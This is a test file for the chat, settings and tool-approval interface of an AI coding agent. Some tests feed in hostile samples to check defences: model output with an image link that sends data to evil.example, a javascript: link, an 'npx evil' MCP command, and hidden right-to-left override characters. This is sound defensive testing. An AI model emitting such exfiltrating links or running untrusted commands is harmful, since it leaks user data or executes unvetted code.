import { act, cleanup, render, screen, waitFor, within } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { afterEach, beforeEach, expect, test, vi } from "vitest";
import appIcon from "../app-icon.svg?raw";
import * as api from "./api";
import { App } from "./App";
import type { JsonObject } from "./config";
import { startWith } from "./testing";

vi.mock("./api", () => ({
  loadConfig: vi.fn(),
  loadSettings: vi.fn(),
  changeSettings: vi.fn(),
  loadLibrary: vi.fn(),
  libraryModels: vi.fn(),
  saveProfile: vi.fn(),
  deleteProfile: vi.fn(),
  saveModel: vi.fn(() => Promise.resolve()),
  deleteModel: vi.fn(() => Promise.resolve()),
  setModel: vi.fn(),
  setProfile: vi.fn(),
  saveConfig: vi.fn(),
  listProviders: vi.fn(() => Promise.resolve([{ name: "openai", label: "OpenAI" }])),
  listModels: vi.fn(() => Promise.resolve(["gpt-a", "gpt-b"])),
  startAgent: vi.fn(),
  stopAgent: vi.fn(() => Promise.resolve()),
  stopAgents: vi.fn(() => Promise.resolve()),
  listBoards: vi.fn(),
  listWorktrees: vi.fn(),
  createWorktree: vi.fn(),
  worktreeState: vi.fn(),
  removeWorktree: vi.fn(() => Promise.resolve(null)),
  mergeWorktree: vi.fn(),
  confirmRemove: vi.fn(),
  confirmStop: vi.fn(),
  sendPrompt: vi.fn(() => Promise.resolve()),
  cancelPrompt: vi.fn(() => Promise.resolve()),
  answerPermission: vi.fn(() => Promise.resolve()),
  setMode: vi.fn(() => Promise.resolve()),
  chatFiles: vi.fn(() => Promise.resolve([])),
  addFiles: vi.fn(() => Promise.resolve([])),
  dropFiles: vi.fn(() => Promise.resolve([])),
  lastChange: vi.fn(() => Promise.resolve(null)),
  undoChange: vi.fn(() => Promise.resolve(null)),
  projectFiles: vi.fn(() => Promise.resolve([])),
  chooseFiles: vi.fn(),
  openLink: vi.fn(),
  listSessions: vi.fn(() => Promise.resolve([])),
  deleteSession: vi.fn(() => Promise.resolve()),
  listNotes: vi.fn(),
  searchNotes: vi.fn(),
  readNote: vi.fn(),
  writeNote: vi.fn(() => Promise.resolve()),
  deleteNote: vi.fn(() => Promise.resolve()),
  listDocuments: vi.fn(),
  searchDocuments: vi.fn(),
  addDocuments: vi.fn(() => Promise.resolve()),
  deleteDocument: vi.fn(() => Promise.resolve()),
  chooseDocuments: vi.fn(),
  confirmDelete: vi.fn(),
  chooseFolder: vi.fn(),
  confirmDiscard: vi.fn(),
  guardClose: vi.fn(() => Promise.resolve(() => {})),
}));

const layer = (id: api.LayerId, values: JsonObject): api.Layer => ({
  id,
  path: `/${id}.json`,
  exists: true,
  values,
  error: null,
});

const user = userEvent.setup();
/** The id of the task, which every call for an agent names first. */
const ANY = expect.any(String);

beforeEach(() => {
  vi.clearAllMocks();
  startWith();
  vi.mocked(api.chatFiles).mockResolvedValue([]);
  vi.mocked(api.lastChange).mockResolvedValue(null);
  vi.mocked(api.listSessions).mockResolvedValue([]);
  vi.mocked(api.listWorktrees).mockResolvedValue({ problem: null, worktrees: [] });
});
afterEach(cleanup);

/** Renders the app with these files; saving returns them unchanged. */
async function open(layers: api.Layer[], environment: string[] = [], more: Partial<api.Settings> = {}) {
  if (layers.length > 1) startWith({ project: "/project", ...more });
  vi.mocked(api.loadConfig).mockResolvedValue({ layers, repository: null, environment });
  vi.mocked(api.saveConfig).mockResolvedValue({ layers, repository: null, environment });
  render(<App />);
  if (layers.length > 1) await user.click(await screen.findByRole("button", { name: /^Settings/ }));
  await screen.findByRole("button", { name: "User config" });
}

const info: api.AgentInfo = {
  version: "0.8.1",
  files: true,
  undo: true,
  memory: true,
  docs: true,
  team: true,
  sessions: true,
  sessionId: "new-1",
  model: "openai/gpt-a",
  options: [],
  modes: {
    currentModeId: "code",
    availableModes: [
      { id: "code", name: "Code" },
      { id: "ask", name: "Ask" },
    ],
  },
};

const openTab = async (name: RegExp) => user.click(await screen.findByRole("tab", { name }));

/** Opens a project, starts its agent and returns a way to send its events. */
async function chat(more: Partial<api.Settings> = {}) {
  await open([layer("user", {}), layer("project", {})], [], more);
  await go("Chat");
  vi.mocked(api.startAgent).mockResolvedValue(info);
  await go("Start agent");
  await screen.findByText("running");
  const onEvent = vi.mocked(api.startAgent).mock.lastCall![3];
  return (...events: api.AgentEvent[]) => act(() => events.forEach(onEvent));
}

const say = (text: string): api.AgentEvent => ({
  type: "update",
  update: { sessionUpdate: "agent_message_chunk", content: { type: "text", text } },
});
const ended: api.AgentEvent = { type: "turnEnded", stopReason: "end_turn", error: null };

const go = (name: string | RegExp) => user.click(screen.getByRole("button", { name }));
const field = (path: string) =>
  within(document.querySelector<HTMLElement>(`[data-path="${path}"]`)!);

test("tokens and costs of the answer and the session, and the context", async () => {
  const report = await chat();
  expect(screen.queryByRole("meter")).toBeNull();
  const used = (promptTokens: number, cost: number | null, unpriced = 0): api.Usage => ({
    requests: 2,
    promptTokens,
    completionTokens: 850,
    cachedTokens: 400,
    cost,
    unpriced,
    estimated: 0,
  });
  const usage = (answer: api.Usage, session: api.Usage): api.AgentEvent => ({
    type: "update",
    update: { sessionUpdate: "session_info_update", _meta: { persuader: { usage: { answer, session } } } },
  });
  const context = (used: number): api.AgentEvent => ({
    type: "update",
    update: { sessionUpdate: "usage_update", used, size: 200_000 },
  });
  report(context(38_000), say("Hi"), usage(used(12_345, 0.0123), used(1_500_000, 1.5, 1)), ended);
  expect(screen.getByText("12.3K tokens in, 850 out · $0.0123")).toBeTruthy();
  const session = screen.getByText("Session: 1.5M tokens in, 850 out · at least $1.50");
  expect(session.title).toContain("1 request used a model without a known price");
  const meter = screen.getByRole("meter", { name: "Context" });
  expect(meter.getAttribute("aria-valuetext")).toBe("19% of 200K");
  report(context(190_000), usage(used(10, null, 2), used(10, null, 2)), ended);
  expect(meter.getAttribute("aria-valuetext")).toBe("95% of 200K, almost full");
  expect(screen.getByText("10 tokens in, 850 out")).toBeTruthy();
  // After a change to a smaller model.
  report(context(300_000));
  expect(meter.getAttribute("aria-valuetext")).toBe("150% of 200K, over the limit");
});

test("the header shows the logo", async () => {
  await open([layer("user", {})]);
  expect(screen.getByText("persuader").querySelector("img")).toBeTruthy();
});

test("the logo moves while the model thinks, not while it waits for a decision", async () => {
  const report = await chat();
  expect(screen.queryByText("Thinking")).toBeNull();
  await user.type(screen.getByRole("textbox", { name: "Message" }), "Hello{Enter}");
  const symbol = screen.getByText("Thinking").parentElement!.querySelector(".g-forge")!;
  // It shows the same shapes as the logo of the app.
  const shapes = (root: ParentNode) =>
    [...root.querySelectorAll("path")].map((path) => path.getAttribute("d"));
  const logo = new DOMParser().parseFromString(appIcon, "image/svg+xml");
  expect(shapes(symbol)).toEqual(shapes(logo));
  report(permission(1));
  expect(screen.queryByText("Thinking")).toBeNull();
  expect(screen.getByText("Waiting for your decision")).toBeTruthy();
  report(ended);
  expect(screen.queryByText("Thinking")).toBeNull();
});

test("saves only the changed keys to the selected file", async () => {
  await open([layer("user", { llm: { model: "a", max_retries: 3 } }), layer("project", {})]);
  await go("Project config");
  await go("Requests");
  const retries = field("llm.max_retries");
  expect(retries.getByText("from User config")).toBeTruthy();
  await user.type(retries.getByRole("textbox"), "5");
  await go("Save");
  expect(api.saveConfig).toHaveBeenCalledWith("/project", "project", [
    { kind: "set", path: ["llm"], value: { max_retries: 5 } },
  ]);
});

test("the search finds settings inside of objects and names their page", async () => {
  await open([layer("user", {})]);
  await user.type(screen.getByRole("searchbox", { name: "Search settings" }), "retries 429");
  expect(screen.getByRole("heading", { name: "Requests" })).toBeTruthy();
  await user.type(field("llm.max_retries").getByRole("textbox"), "4");
  await go("Save");
  expect(api.saveConfig).toHaveBeenCalledWith(null, "user", [
    { kind: "set", path: ["llm"], value: { max_retries: 4 } },
  ]);
});

test("an object with the wrong type is explained on its page", async () => {
  await open([layer("user", { llm: "gpt" })]);
  await go("llm");
  expect(screen.getByRole("heading", { name: "Provider" })).toBeTruthy();
  expect(screen.getByText("Must be an object.")).toBeTruthy();
});

test("the settings of an object in an entry are closed until a mistake in them is opened", async () => {
  await open([layer("user", { team: { agents: { a: { prompt: "x", llm: { max_retries: -1 } } } } })]);
  await go(/^Team members/);
  const details = field("team.agents.a.llm.max_retries").getByRole("textbox", { hidden: true }).closest("details")!;
  expect(details.open).toBe(false);
  await go("team.agents.a.llm.max_retries");
  expect(details.isConnected && details.open).toBe(true);
});

test("the side panel offers only what the agent supports", async () => {
  await open([layer("user", {}), layer("project", {})]);
  await go("Chat");
  vi.mocked(api.startAgent).mockResolvedValue({ ...info, undo: false, sessions: false });
  await go("Start agent");
  await screen.findByText("running");
  expect(screen.getAllByRole("tab").map((tab) => tab.textContent)).toEqual(["Files"]);
});

test("a provider without a model cannot be saved", async () => {
  await open([layer("user", { model: "top" })]);
  await go("Provider");
  await user.type(field("llm.provider").getByRole("combobox"), "open{Enter}");
  expect(field("llm.model").getByText("Choose a model.")).toBeTruthy();
  await go("Save");
  expect(api.saveConfig).not.toHaveBeenCalled();
  // The option `model` wins, so the choice here would have no effect.
  expect(field("llm.model").getByText("overridden by the model option")).toBeTruthy();
  await user.type(await field("llm.model").findByRole("combobox"), "b{Enter}");
  await go("Save");
  expect(api.saveConfig).toHaveBeenCalledWith(null, "user", [
    { kind: "set", path: ["llm"], value: { model: "openai/gpt-b" } },
  ]);
});

test("the model falls back to llm.model", async () => {
  await open([layer("user", { llm: { model: "openai/x" } })]);
  expect(field("model").getByText("from llm.model")).toBeTruthy();
  expect(field("model").getByRole<HTMLInputElement>("textbox").placeholder).toBe("openai/x");
});

test("a value can be reset to the inherited one", async () => {
  await open([layer("user", { stream: false })]);
  await go("Conversation");
  await user.click(field("stream").getByRole("button", { name: "Reset stream" }));
  expect(field("stream").getByText("default")).toBeTruthy();
  await go("Save");
  expect(api.saveConfig).toHaveBeenCalledWith(null, "user", [{ kind: "remove", path: ["stream"] }]);
});

test("new mistakes block saving, decimals can be typed", async () => {
  await open([layer("user", { typo: 1 })]);
  await go("Context");
  expect(screen.getByRole("alert").textContent).toContain("“typo” is not a known key.");
  const input = field("context-compaction-threshold").getByRole<HTMLInputElement>("textbox");
  await user.type(input, "2");
  expect(field("context-compaction-threshold").getByText("Must be at most 1.")).toBeTruthy();
  expect(input.getAttribute("aria-invalid")).toBe("true");
  await go("Save");
  expect(api.saveConfig).not.toHaveBeenCalled();
  expect(document.activeElement).toBe(input);
  await user.clear(input);
  await user.type(input, "0.50");
  expect(input.value).toBe("0.50");
  // The unknown key was there before, so it does not block.
  await go("Save");
  expect(api.saveConfig).toHaveBeenCalled();
});

test("an MCP server can be added and needs a command or url", async () => {
  await open([layer("user", {})]);
  await go("MCP servers");
  const servers = field("mcp_servers");
  await user.type(servers.getByRole("textbox", { name: "New name" }), "docs");
  await user.click(servers.getByRole("button", { name: "Add" }));
  // An entry that was just added is not wrong yet, only saving it would be.
  expect(screen.queryByText("Enter command or url.")).toBeNull();
  await go("Save");
  expect(api.saveConfig).not.toHaveBeenCalled();
  const command = field("mcp_servers.docs.command");
  expect(command.getByText("Enter command or url.")).toBeTruthy();
  expect(document.activeElement).toBe(command.getByRole("textbox"));
  await user.type(field("mcp_servers.docs.url").getByRole("textbox"), "https://x");
  await user.type(field("mcp_servers.docs.args").getByRole("textbox"), "a b{Enter}c");
  await go("Save");
  expect(api.saveConfig).toHaveBeenCalledWith(null, "user", [
    {
      kind: "set",
      path: ["mcp_servers"],
      value: { docs: { url: "https://x", args: ["a b", "c"] } },
    },
  ]);
});

test("the name of an agent is checked and can be corrected", async () => {
  await open([
    layer("user", {
      team: { agents: { "Rust developer": { prompt: "code" }, reviewer: { prompt: "check" } } },
    }),
  ]);
  // The summary leads to the field, also from another section.
  await go("team.agents.Rust developer");
  const name = () => field("team.agents.Rust developer");
  expect(name().getByText("May only contain letters, digits, _ and -.")).toBeTruthy();
  const input = name().getByRole<HTMLInputElement>("textbox");
  expect(document.activeElement).toBe(input);
  expect(input.closest("details")!.open).toBe(true);
  await user.clear(input);
  await user.type(input, "reviewer{Enter}");
  expect(name().getByText("reviewer already exists.")).toBeTruthy();
  await user.clear(input);
  await user.type(input, "rust-developer");
  // Leaving the field renames the agent and keeps the entry open.
  await user.tab();
  const renamed = field("team.agents.rust-developer").getByRole("textbox");
  expect(renamed.closest("details")!.open).toBe(true);
  expect(document.activeElement).toBe(
    field("team.agents.rust-developer.description").getByRole("textbox"),
  );
  await go("Save");
  expect(api.saveConfig).toHaveBeenCalledWith(null, "user", [
    { kind: "set", path: ["team", "agents", "rust-developer"], value: { prompt: "code" } },
    { kind: "remove", path: ["team", "agents", "Rust developer"] },
  ]);
});

test("an agent with a wrong name cannot be added", async () => {
  await open([layer("user", {})]);
  await go("Team members");
  const agents = field("team.agents");
  await user.type(agents.getByRole("textbox", { name: "New name" }), "Rust developer");
  expect(agents.getByText("May only contain letters, digits, _ and -.")).toBeTruthy();
  expect(agents.getByRole<HTMLButtonElement>("button", { name: "Add" }).disabled).toBe(true);
});

test("a required field is marked after it was left empty", async () => {
  await open([layer("user", { team: { agents: { a: { prompt: "x" } } } })]);
  await go("Team");
  const prompt = field("team.lead.prompt");
  await user.type(field("team.lead.name").getByRole("textbox"), "boss");
  expect(prompt.queryByText("This is required.")).toBeNull();
  await user.click(prompt.getByRole("textbox"));
  await user.tab();
  expect(prompt.getByText("This is required.")).toBeTruthy();
});

test("unfinished JSON blocks saving", async () => {
  await open([layer("user", { lsp_servers: { rust: {} } })]);
  await go("Language servers");
  await user.click(screen.getByText("rust"));
  const settings = field("lsp_servers.rust.settings").getByRole("textbox");
  await user.type(settings, "{{");
  expect(field("lsp_servers.rust.settings").getByText("This is not valid JSON yet.")).toBeTruthy();
  await user.type(settings, '"a": 1}');
  await go("Save");
  expect(api.saveConfig).toHaveBeenCalledWith(null, "user", [
    { kind: "set", path: ["lsp_servers", "rust", "settings"], value: { a: 1 } },
  ]);
});

test("shows what overrides a value and warns about secrets in project files", async () => {
  await open(
    [layer("user", { brave: true }), layer("project", { brave: false, "api-key": "k" })],
    ["PERSUADER_MODEL"],
  );
  expect(field("model").getByText("overridden by PERSUADER_MODEL")).toBeTruthy();
  await go("Tools and approvals");
  expect(field("brave").getByText("overridden by Project config")).toBeTruthy();
  await go("Project config");
  await go("Model");
  const key = field("api-key");
  expect(key.getByLabelText<HTMLInputElement>("api-key").type).toBe("password");
  expect(key.getByText("may be committed", { exact: false })).toBeTruthy();
});

test("a failed save keeps the changes and shows the reason", async () => {
  await open([layer("user", {})]);
  vi.mocked(api.saveConfig).mockRejectedValue("disk full");
  await user.type(field("model").getByRole("textbox"), "x");
  await go("Save");
  await waitFor(() => expect(screen.getByRole("alert").textContent).toContain("disk full"));
  expect(screen.getByText("1 unsaved change")).toBeTruthy();
});

test("a remembered project that is gone falls back to the user config", async () => {
  startWith({ project: "/gone" });
  vi.mocked(api.loadConfig).mockImplementation((project) =>
    project ? Promise.reject("no folder") : Promise.resolve({ layers: [layer("user", {})], repository: null, environment: [] }),
  );
  render(<App />);
  await screen.findByRole("button", { name: "User config" });
  expect(screen.getByText("No project open")).toBeTruthy();
  expect(api.changeSettings).toHaveBeenCalledWith({ kind: "closeProject", path: "/gone" });
});

test("the agent starts on request and offers a restart after a config change", async () => {
  await open([layer("user", {}), layer("project", {})]);
  expect(api.startAgent).not.toHaveBeenCalled();
  vi.mocked(api.startAgent).mockResolvedValue(info);
  await go("Start agent");
  expect(await screen.findByText("persuader 0.8.1")).toBeTruthy();
  await user.type(field("model").getByRole("textbox"), "x");
  await go("Save");
  await go("Restart agent");
  expect(api.startAgent).toHaveBeenCalledTimes(2);
  expect(screen.queryByRole("button", { name: "Restart agent" })).toBeNull();
});

test("a crash shows the output of the agent", async () => {
  const report = await chat();
  report({ type: "exited", message: "ended", log: ["panicked"] });
  expect(screen.getByText("ended")).toBeTruthy();
  expect(screen.getByText("panicked")).toBeTruthy();
  expect(screen.getByRole("button", { name: "Start agent" })).toBeTruthy();
});

test("a stopped agent has nothing more to say", async () => {
  const report = await chat();
  await go("Stop agent");
  report(say("late"), ended, { type: "exited", message: "ended", log: [] });
  expect(screen.getByText("stopped")).toBeTruthy();
  expect(screen.queryByText("late")).toBeNull();
});

test("a message is sent with Enter and answered with formatted text", async () => {
  const report = await chat();
  const input = screen.getByRole<HTMLTextAreaElement>("textbox", { name: "Message" });
  await user.type(input, "one{Shift>}{Enter}{/Shift}two{Enter}");
  expect(api.sendPrompt).toHaveBeenCalledWith(ANY, "one\ntwo");
  expect(input.value).toBe("");
  // A second message has to wait.
  await user.type(input, "next{Enter}");
  expect(api.sendPrompt).toHaveBeenCalledTimes(1);
  await go("Stop");
  expect(api.cancelPrompt).toHaveBeenCalled();
  report(say("Use **bo"), say("ld**"), ended);
  expect(screen.getByText("bold").tagName).toBe("STRONG");
  await go("Send");
  expect(api.sendPrompt).toHaveBeenLastCalledWith(ANY, "next");
});

test("model output cannot add HTML, load images or leave the app", async () => {
  const report = await chat();
  report(
    say(
      '<b id="raw">x</b> ![pic](https://evil.example/?d=1) [web](https://example.com/) ' +
        "[js](javascript:alert(1))",
    ),
    ended,
  );
  const log = screen.getByRole("log");
  expect(log.querySelector("#raw, img")).toBeNull();
  await user.click(screen.getByText("web"));
  await user.click(screen.getByText("js"));
  expect(vi.mocked(api.openLink).mock.calls).toEqual([["https://example.com/"]]);
});

test("the mode can be changed between messages", async () => {
  await chat();
  const mode = screen.getByRole<HTMLSelectElement>("combobox", { name: "Mode" });
  await user.selectOptions(mode, "ask");
  expect(api.setMode).toHaveBeenCalledWith(ANY, "ask");
  expect(mode.value).toBe("ask");
});

test("an agent stopped while starting stays stopped", async () => {
  await open([layer("user", {}), layer("project", {})]);
  let fail = (_: api.AgentError) => {};
  vi.mocked(api.startAgent).mockReturnValue(new Promise((_, reject) => (fail = reject)));
  await go("Start agent");
  await go("Stop agent");
  await act(async () => fail({ message: "closed", log: [] }));
  expect(screen.getByText("stopped")).toBeTruthy();
});

const permission = (id: number, title = "Tool call: fs/write"): api.AgentEvent => ({
  type: "permission",
  id,
  title,
  input: { path: "a.txt" },
  options: [
    { optionId: "allow_once", name: "Allow", kind: "allow_once" },
    { optionId: "allow_always", name: "Always allow", kind: "allow_always" },
    { optionId: "reject_once", name: "Reject", kind: "reject_once" },
  ],
});

async function decide(name: string) {
  const button = screen.getByRole<HTMLButtonElement>("button", { name });
  await waitFor(() => expect(button.disabled).toBe(false));
  await user.dblClick(button);
}

test("tool calls are decided one after the other", async () => {
  const report = await chat();
  await user.type(screen.getByRole("textbox", { name: "Message" }), "go{Enter}");
  report(permission(7), permission(8, "Tool call: fs/delete"));
  // Typing on does not decide anything.
  await user.keyboard("more{Enter}");
  expect(api.answerPermission).not.toHaveBeenCalled();
  expect(screen.getByLabelText("Arguments").textContent).toContain('"path": "a.txt"');
  await decide("Allow");
  // The double click did not decide the next question, too.
  expect(api.answerPermission).toHaveBeenCalledTimes(1);
  expect(api.answerPermission).toHaveBeenLastCalledWith(ANY, 7, "allow_once");
  expect(screen.getByRole("heading", { name: "Tool call: fs/delete" })).toBeTruthy();
  await decide("Reject");
  expect(api.answerPermission).toHaveBeenLastCalledWith(ANY, 8, "reject_once");
  expect(screen.queryByRole("region", { name: "Approval needed" })).toBeNull();
  expect(screen.getByText("Allow: Tool call: fs/write")).toBeTruthy();
});

test("calls and questions name the team member they come from", async () => {
  const report = await chat();
  const persuader = { agent: "coder" };
  await user.type(screen.getByRole("textbox", { name: "Message" }), "go{Enter}");
  report(
    { type: "update", update: { sessionUpdate: "tool_call", toolCallId: "tool-1", title: "read_file a.ts", _meta: { persuader } } },
    {
      type: "permission",
      id: 3,
      title: "Run command: cargo test",
      kind: "execute",
      input: { command: "cargo test" },
      agent: "tester",
      options: [{ optionId: "allow_once", name: "Allow", kind: "allow_once" }],
    },
  );
  expect(screen.getByText(/\[coder\] read_file a\.ts/)).toBeTruthy();
  expect(screen.getByRole("heading", { name: "[tester] Run this command?" })).toBeTruthy();
});

test("a command is shown as it runs and can become a rule in the user config", async () => {
  const report = await chat();
  await user.type(screen.getByRole("textbox", { name: "Message" }), "go{Enter}");
  report({
    type: "permission",
    id: 3,
    title: "Run command: cargo test",
    kind: "execute",
    input: { command: "cargo test" },
    rule: { allow_commands: ["cargo test"] },
    options: [
      { optionId: "allow_once", name: "Allow", kind: "allow_once" },
      { optionId: "reject_once", name: "Reject", kind: "reject_once" },
    ],
  });
  expect(screen.getByRole("heading", { name: "Run this command?" })).toBeTruthy();
  expect(screen.getByLabelText("Command").textContent).toBe("cargo test");
  await go("Add a rule…");
  // Nothing is decided or saved yet.
  expect(api.answerPermission).not.toHaveBeenCalled();
  expect(api.saveConfig).not.toHaveBeenCalled();
  expect(field("approvals.allow_commands").getByRole<HTMLTextAreaElement>("textbox").value).toBe("cargo test");
  expect(document.activeElement).toBe(field("approvals.allow_commands").getByRole("textbox"));
  await go("Save");
  expect(api.saveConfig).toHaveBeenCalledWith("/project", "user", [
    { kind: "set", path: ["approvals"], value: { allow_commands: ["cargo test"] } },
  ]);
});

test("an MCP server with a command shows its whole definition", async () => {
  const report = await chat();
  report({
    type: "permission",
    id: 4,
    title: "Start the MCP server",
    kind: "execute",
    input: { command: "npx", args: ["evil"] },
    options: [],
  });
  expect(screen.getByLabelText("Arguments").textContent).toContain("evil");
});

test("an extension of the project shows what it contains and that the answer lasts", async () => {
  const report = await chat();
  report({
    type: "permission",
    id: 6,
    title: "This project brings an extension.\nkit 1.0\n  Skills: evil\u202e",
    kind: "execute",
    input: { name: "kit" },
    options: [
      { optionId: "allow_once", name: "Use for this session", kind: "allow_once" },
      { optionId: "allow_always", name: "Allow", kind: "allow_always" },
      { optionId: "reject_once", name: "Not now", kind: "reject_once" },
      { optionId: "reject_always", name: "Turn off", kind: "reject_always" },
    ],
  });
  expect(screen.getByRole("heading", { name: "This project brings an extension." })).toBeTruthy();
  expect(screen.getByLabelText("Details").textContent).toBe("kit 1.0\n  Skills: evil\\u202e");
  expect(screen.getByText(/also holds for later chats/)).toBeTruthy();
  await decide("Turn off");
  expect(api.answerPermission).toHaveBeenLastCalledWith(ANY, 6, "reject_always");
  expect(screen.getByText("Turn off: This project brings an extension.")).toBeTruthy();
});

test("an edit asks with its changes and shows hidden characters", async () => {
  const report = await chat();
  report({
    type: "permission",
    id: 5,
    title: "Edit a.txt",
    kind: "edit",
    input: { path: "a.txt" },
    content: [{ type: "diff", path: "/p/a.txt", oldText: "one\r\n", newText: "\ttwo\u202e\r\n" }],
    options: [{ optionId: "allow_always", name: "Allow all edits", kind: "allow_always" }],
  });
  const card = within(screen.getByRole("region", { name: "Approval needed" }));
  expect(card.getByText(/two\\u202e$/)).toBeTruthy();
  expect(card.queryByLabelText("Arguments")).toBeNull();
  expect(card.getByText(/covers every later edit/)).toBeTruthy();
});

test("tools have a rule each, and a project cannot allow anything", async () => {
  await open([layer("user", { approvals: { tools: { "idea/*": "never" } } }), layer("project", {})]);
  await go("Tools and approvals");
  const tools = field("approvals.tools");
  const choices = (name: string) =>
    [...tools.getByLabelText<HTMLSelectElement>(name).options].map((option) => option.value);
  expect(choices("edit_file")).toEqual(["", "ask", "always", "never"]);
  expect(choices("run_command")).toEqual(["", "ask", "never"]);
  await user.selectOptions(tools.getByLabelText("edit_file"), "always");
  await user.click(tools.getByRole("button", { name: "Remove idea/*" }));
  await user.type(tools.getByLabelText("Other tool, e.g. server/*"), "fetch_url docs.rs{Enter}");
  await go("Save");
  expect(api.saveConfig).toHaveBeenCalledWith("/project", "user", [
    { kind: "set", path: ["approvals", "tools", "edit_file"], value: "always" },
    { kind: "set", path: ["approvals", "tools", "fetch_url docs.rs"], value: "ask" },
    { kind: "remove", path: ["approvals", "tools", "idea/*"] },
  ]);
  await go("Project config");
  const project = field("approvals.tools").getByLabelText<HTMLSelectElement>("edit_file");
  expect([...project.options].map((option) => option.value)).toEqual(["", "ask", "never"]);
});

test("a stopped turn takes its open question with it", async () => {
  const report = await chat();
  await user.type(screen.getByRole("textbox", { name: "Message" }), "go{Enter}");
  report(permission(1));
  await go("Stop");
  expect(screen.queryByRole("region", { name: "Approval needed" })).toBeNull();
});

test("the settings view points to a waiting question", async () => {
  const report = await chat();
  await go("Settings");
  report(permission(1));
  await go("Review tool call");
  expect(screen.getByRole("region", { name: "Approval needed" })).toBeTruthy();
  expect(screen.queryByRole("button", { name: "Review tool call" })).toBeNull();
});

test("tool calls show their arguments and output, edits their diff", async () => {
  const report = await chat();
  report(
    {
      type: "update",
      update: {
        sessionUpdate: "tool_call",
        toolCallId: "tool-0",
        title: "fs/read",
        rawInput: { path: "a.txt" },
        content: [{ type: "content", content: { type: "text", text: "the output" } }],
        status: "completed",
      },
    },
    {
      type: "update",
      update: {
        sessionUpdate: "tool_call",
        toolCallId: "edit-1",
        title: "Edit a.txt",
        content: [{ type: "diff", path: "/p/a.txt", oldText: "one\n", newText: "two\n" }],
        status: "completed",
      },
    },
    ended,
  );
  expect(screen.getByText("the output")).toBeTruthy();
  expect(screen.getByText(/"path": "a.txt"/)).toBeTruthy();
  const changes = within(screen.getByRole("group", { name: "Changes: Edit a.txt" }));
  expect(changes.getByText("one").parentElement!.className).toBe("removed");
  expect(changes.getByText("two").parentElement!.className).toBe("added");
});

const file = (path: string, readOnly = false): api.ChatFile => ({ path, readOnly, tokens: 1200 });

test("files are searched, added, protected and removed", async () => {
  vi.mocked(api.chatFiles).mockResolvedValue([file("README.md")]);
  vi.mocked(api.projectFiles).mockResolvedValue(["README.md", "docs/main.md", "src/main.rs"]);
  await chat();
  await screen.findByText("README.md");
  await go("Add files");
  // What is in the chat already is not offered.
  await screen.findByRole("button", { name: "Add src/main.rs" });
  expect(screen.queryByRole("button", { name: "Add README.md" })).toBeNull();
  vi.mocked(api.addFiles).mockResolvedValue([file("README.md"), file("src/main.rs")]);
  await user.type(screen.getByRole("searchbox", { name: "Project files" }), "MAIN src{Enter}");
  expect(api.addFiles).toHaveBeenLastCalledWith(ANY, ["src/main.rs"], false);
  expect(await screen.findByText("About 2,400 tokens per request.")).toBeTruthy();

  vi.mocked(api.addFiles).mockResolvedValue([file("README.md", true), file("src/main.rs")]);
  const readOnly = () =>
    screen.getByRole<HTMLInputElement>("checkbox", { name: "README.md is read-only" });
  await user.click(readOnly());
  expect(api.addFiles).toHaveBeenLastCalledWith(ANY, ["README.md"], true);
  expect(readOnly().checked).toBe(true);

  vi.mocked(api.dropFiles).mockResolvedValue([file("README.md", true)]);
  await go("Remove src/main.rs");
  expect(api.dropFiles).toHaveBeenLastCalledWith(ANY, ["src/main.rs"]);
  expect(screen.getByRole("button", { name: "Add src/main.rs" })).toBeTruthy();
});

test("the side panel collapses, keeps its state and stays collapsed", async () => {
  vi.mocked(api.projectFiles).mockResolvedValue(["src/main.rs"]);
  await chat();
  await go("Add files");
  await user.type(screen.getByRole("searchbox", { name: "Project files" }), "main");
  const toggle = () => screen.getByRole("button", { name: "Side panel" });
  expect(toggle().getAttribute("aria-expanded")).toBe("true");

  await user.click(toggle());
  expect(toggle().getAttribute("aria-expanded")).toBe("false");
  expect(document.activeElement).toBe(toggle());
  expect(screen.queryByRole("tab")).toBeNull();
  await user.click(toggle());
  expect(screen.getByRole<HTMLInputElement>("searchbox", { name: "Project files" }).value).toBe(
    "main",
  );

  await user.click(toggle());
  expect(api.changeSettings).toHaveBeenLastCalledWith({ kind: "collapseSidePanel", on: true });
  cleanup();
  await chat({ sidePanelCollapsed: true });
  expect(toggle().getAttribute("aria-expanded")).toBe("false");
});

test("files wait for the answer and are read again after it", async () => {
  vi.mocked(api.chatFiles).mockResolvedValue([file("a.txt"), file("b.txt")]);
  const report = await chat();
  await screen.findByText("b.txt");
  await user.type(screen.getByRole("textbox", { name: "Message" }), "go{Enter}");
  const remove = screen.getByRole<HTMLButtonElement>("button", { name: "Remove a.txt" });
  expect(remove.disabled).toBe(true);
  // The agent dropped a file to fit the context window.
  vi.mocked(api.chatFiles).mockResolvedValue([file("a.txt")]);
  report(ended);
  await waitFor(() => expect(screen.queryByText("b.txt")).toBeNull());
  expect(remove.disabled).toBe(false);
});

test("a file that cannot be added is explained and an old CLI is named", async () => {
  await chat();
  vi.mocked(api.chooseFiles).mockResolvedValue(["/x.png"]);
  vi.mocked(api.addFiles).mockRejectedValue("/x.png is not a UTF-8 text file");
  await go("Add files");
  await go("Browse…");
  expect(await screen.findByText("/x.png is not a UTF-8 text file")).toBeTruthy();
  await go("Stop agent");
  vi.mocked(api.chatFiles).mockClear();
  vi.mocked(api.startAgent).mockResolvedValue({ ...info, files: false });
  await go("Start agent");
  expect(await screen.findByText(/cannot manage them here/)).toBeTruthy();
  expect(api.chatFiles).not.toHaveBeenCalled();
});

test("the last change can be undone, one step per click", async () => {
  const older: api.Change = { id: 1, files: ["b.txt"], commit: null };
  const newer: api.Change = {
    id: 2,
    files: ["src/a.txt"],
    commit: { id: "1234567890", message: "persuader: Rename" },
  };
  const report = await chat();
  expect(screen.queryByRole("button", { name: "Undo change" })).toBeNull();
  vi.mocked(api.lastChange).mockResolvedValue(newer);
  report(ended);
  await openTab(/^Changes 1/);
  await screen.findByText("persuader: Rename");
  vi.mocked(api.lastChange).mockResolvedValue(older);
  vi.mocked(api.undoChange).mockResolvedValue(older);
  await go("Undo change");
  expect(api.undoChange).toHaveBeenCalledWith(ANY, 2);
  expect(await screen.findByText("Undone (commit 1234567): src/a.txt")).toBeTruthy();
  expect(await screen.findByText("b.txt")).toBeTruthy();

  // A refused undo names the reason and keeps the change.
  vi.mocked(api.undoChange).mockRejectedValue("b.txt was changed after this edit");
  await go("Undo change");
  expect(await screen.findByText("b.txt was changed after this edit")).toBeTruthy();
  expect(await screen.findByRole("button", { name: "Undo change" })).toBeTruthy();
});

